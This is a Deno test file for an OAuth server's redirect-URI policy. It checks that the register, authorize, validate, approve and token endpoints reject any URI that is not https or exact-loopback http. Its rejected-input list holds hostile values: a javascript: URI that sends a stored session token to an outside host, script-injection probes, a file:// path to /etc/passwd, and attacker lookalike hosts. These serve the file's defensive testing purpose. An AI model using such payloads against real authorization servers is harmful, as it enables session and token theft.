// redirect-uri_test — CS-01: OAuth redirect_uri is https:// or loopback
// http:// only, at /register AND at /authorize, /validate, /approve, /token
// (so rows registered before the policy stop working). No network: Supabase
// REST/RPC/auth calls are answered by a fetch stub.
import { assert, assertEquals } from "jsr:@std/assert@0.224.0";
import { setEnv, stubFetch } from "../_shared/test-harness.ts";
import { isAllowedRedirectUri } from "./router.ts";
import { handleOAuth } from "./oauth.ts";

const BAD = [
  "javascript://localhost/%0Afetch('//x/'+localStorage.getItem('sb'))//",
  "javascript://127.0.0.1/%0Aalert(1)//",
  "JavaScript://[::1]/%0Aalert(1)//",
  "data://localhost/text/html,<script>alert(1)</script>",
  "vbscript://localhost/x",
  "file://localhost/etc/passwd",
  "myapp://localhost/cb",
  "cursor://anysphere.cursor-retrieval/oauth",
  "http://evil.example/cb",
  "http://localhost.evil.example/cb",
  "http://127.0.0.2/cb",
  "https://user:pw@app.example/cb",
  "https://app.example/cb#frag",
  " https://app.example/cb",
  "https://app.example/c b",
  "https:\\\\evil.example",
  "",
];
const GOOD = [
  "https://app.example/cb",
  "https://claude.ai/api/mcp/auth_callback",
  "http://localhost:8765/callback",
  "http://127.0.0.1:53682/",
  "http://[::1]:9000/cb?x=1",
  "http://localhost/cb",
];

Deno.test("isAllowedRedirectUri: https or exact-loopback http only", () => {
  for (const u of BAD) assertEquals(isAllowedRedirectUri(u), false, u);
  for (const u of GOOD) assertEquals(isAllowedRedirectUri(u), true, u);
  assertEquals(isAllowedRedirectUri(undefined), false);
  assertEquals(isAllowedRedirectUri(42), false);
});

const JS_URI = BAD[0];
const CHALLENGE = "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM";

/** Supabase stub: limiter passes, the client row carries `uris`, auth resolves user u1. */
async function withSupabase<T>(uris: string[], fn: (seen: { url: string; method: string; body: string }[]) => Promise<T>): Promise<T> {
  const restoreEnv = setEnv({ SUPABASE_URL: "https://stub.supabase.co", SUPABASE_SERVICE_ROLE_KEY: "svc", SUPABASE_ANON_KEY: "anon" });
  const json = (v: unknown) => new Response(JSON.stringify(v), { status: 200, headers: { "content-type": "application/json" } });
  const { seen, restore } = stubFetch((url, method) => {
    if (url.includes("/rpc/check_and_log_rate_limit")) return json({ ok: true, remaining: 9 });
    if (url.includes("/rpc/")) return json(null);
    if (url.includes("/auth/v1/user")) return json({ id: "00000000-0000-0000-0000-0000000000u1", aud: "authenticated" });
    if (url.includes("/auth/v1/")) return new Response("{}", { status: 404 });
    if (url.includes("/rest/v1/mcp_oauth_clients") && method === "GET") return json({ redirect_uris: uris });
    if (url.includes("/rest/v1/mcp_oauth_clients") && method === "POST") return new Response(null, { status: 201 });
    if (url.includes("/rest/v1/mcp_auth_codes") && method === "GET") {
      return json({
        client_id: "jw3cli_x", user_id: "u1", redirect_uri: uris[0], scopes: ["mcp:read"],
        code_challenge: CHALLENGE, expires_at: new Date(Date.now() + 60_000).toISOString(), used_at: null,
      });
    }
    if (url.includes("/rest/v1/mcp_auth_codes") && method === "PATCH") return json({ code_hash: "h" });
    if (url.includes("/rest/v1/") && method === "POST") return new Response(null, { status: 201 });
    return json(null);
  });
  try { return await fn(seen); } finally { restore(); restoreEnv(); }
}

const base = "https://stub.supabase.co/functions/v1/mcp-oauth";

Deno.test("/register refuses javascript:/custom schemes and keeps only allowed URIs", async () => {
  await withSupabase([], async (seen) => {
    const res = await handleOAuth(new Request(`${base}/register`, {
      method: "POST", headers: { "content-type": "application/json" },
      body: JSON.stringify({ redirect_uris: [JS_URI, "myapp://localhost/cb"], client_name: "x" }),
    }));
    assertEquals(res.status, 400);
    assert(!seen.some((s) => s.method === "POST" && s.url.includes("mcp_oauth_clients")), "no client row written");
  });
  await withSupabase([], async (seen) => {
    const res = await handleOAuth(new Request(`${base}/register`, {
      method: "POST", headers: { "content-type": "application/json" },
      body: JSON.stringify({ redirect_uris: [JS_URI, "http://127.0.0.1:8765/cb"] }),
    }));
    assertEquals(res.status, 200);
    const body = await res.json();
    assertEquals(body.redirect_uris ?? body.data?.redirect_uris, ["http://127.0.0.1:8765/cb"]);
    const insert = seen.find((s) => s.method === "POST" && s.url.includes("mcp_oauth_clients"));
    assert(insert && !insert.body.includes("javascript"), "stored URIs exclude the script URL");
  });
});

Deno.test("/authorize refuses a legacy row's javascript: redirect_uri (no 302 to the approve page)", async () => {
  await withSupabase([JS_URI], async () => {
    const q = new URLSearchParams({
      response_type: "code", client_id: "jw3cli_x", redirect_uri: JS_URI, state: "s",
      code_challenge: CHALLENGE, code_challenge_method: "S256", scope: "mcp:read",
    });
    const res = await handleOAuth(new Request(`${base}/authorize?${q}`));
    assertEquals(res.status, 400);
  });
  // Control: an allowed URI on the same path still redirects.
  await withSupabase(["http://localhost:8765/cb"], async () => {
    const q = new URLSearchParams({
      response_type: "code", client_id: "jw3cli_x", redirect_uri: "http://localhost:8765/cb", state: "s",
      code_challenge: CHALLENGE, code_challenge_method: "S256", scope: "mcp:read",
    });
    const res = await handleOAuth(new Request(`${base}/authorize?${q}`));
    assertEquals(res.status, 302);
  });
});

Deno.test("/validate refuses a legacy row's javascript: redirect_uri (deny path)", async () => {
  await withSupabase([JS_URI], async () => {
    const q = new URLSearchParams({ client_id: "jw3cli_x", redirect_uri: JS_URI });
    const res = await handleOAuth(new Request(`${base}/validate?${q}`));
    assertEquals(res.status, 400);
  });
});

Deno.test("/approve refuses a legacy row's javascript: redirect_uri (no code minted)", async () => {
  await withSupabase([JS_URI], async (seen) => {
    const res = await handleOAuth(new Request(`${base}/approve`, {
      method: "POST",
      headers: { "content-type": "application/json", authorization: "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1MSJ9.x" },
      body: JSON.stringify({ client_id: "jw3cli_x", redirect_uri: JS_URI, code_challenge: CHALLENGE, state: "s", scope: "mcp:read" }),
    }));
    assertEquals(res.status, 400);
    assert(!seen.some((s) => s.method === "POST" && s.url.includes("mcp_auth_codes")), "no code row written");
  });
});

Deno.test("/token refuses a code bound to a javascript: redirect_uri (no PAT minted)", async () => {
  await withSupabase([JS_URI], async (seen) => {
    const res = await handleOAuth(new Request(`${base}/token`, {
      method: "POST", headers: { "content-type": "application/json" },
      body: JSON.stringify({
        grant_type: "authorization_code", code: "jw3code_x", code_verifier: "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk",
        redirect_uri: JS_URI, client_id: "jw3cli_x",
      }),
    }));
    assertEquals(res.status, 400);
    assert(!seen.some((s) => s.url.includes("mcp_tokens")), "no token row written");
  });
});
